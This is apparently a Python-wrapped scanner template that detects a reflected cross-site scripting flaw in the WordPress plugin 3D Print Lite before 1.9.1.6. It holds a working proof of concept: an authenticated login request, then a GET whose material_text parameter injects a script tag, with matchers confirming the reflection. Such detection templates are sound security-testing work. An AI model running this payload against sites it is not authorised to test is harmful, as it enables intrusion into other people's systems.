# -*- coding: utf-8 -*-
# POC: 3D Print Lite < 1.9.1.6 - Reflected Cross-Site Scripting  [severity: medium]
# 源文件: 3d-print-lite-xss.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '3d-print-lite-xss',
 'info': {'name': '3D Print Lite < 1.9.1.6 - Reflected Cross-Site Scripting',
          'author': 'r3Y3r53',
          'severity': 'medium',
          'description': 'The plugin does not sanitise and escape some user input before '
                         'outputting it back in attributes, leading to Reflected Cross-Site '
                         'Scripting issues\n',
          'remediation': 'Update to plugin version 1.9.1.6 or latest',
          'reference': ['https://wpscan.com/vulnerability/5909e225-5756-472e-a2fc-3ac52c7fb909',
                        'https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-3dprint-lite-cross-site-scripting-1-9-1-5/'],
          'metadata': {'verified': True, 'max-request': 2},
          'tags': '3dprint,lite,authenticated,wpscan,xss,wordpress,wp-plugin,wp'},
 'http': [{'raw': ['POST /wp-login.php HTTP/1.1\n'
                   'Host: {{Hostname}}\n'
                   'Content-Type: application/x-www-form-urlencoded\n'
                   '\n'
                   'log={{username}}&pwd={{password}}&wp-submit=Log+In\n',
                   'GET '
                   '/wp-admin/admin.php?page=p3dlite_materials&material_text="><script>alert(document.domain)</script> '
                   'HTTP/1.1\n'
                   'Host: {{Hostname}}\n'],
           'matchers': [{'type': 'dsl',
                         'dsl': ['status_code_2 == 200',
                                 'contains(content_type_2, "text/html")',
                                 'contains(body_2, "<script>alert(document.domain)</script>")',
                                 'contains(body_2, "3dprint-lite_page_p3dlite_materials")'],
                         'condition': 'and'}]}]}
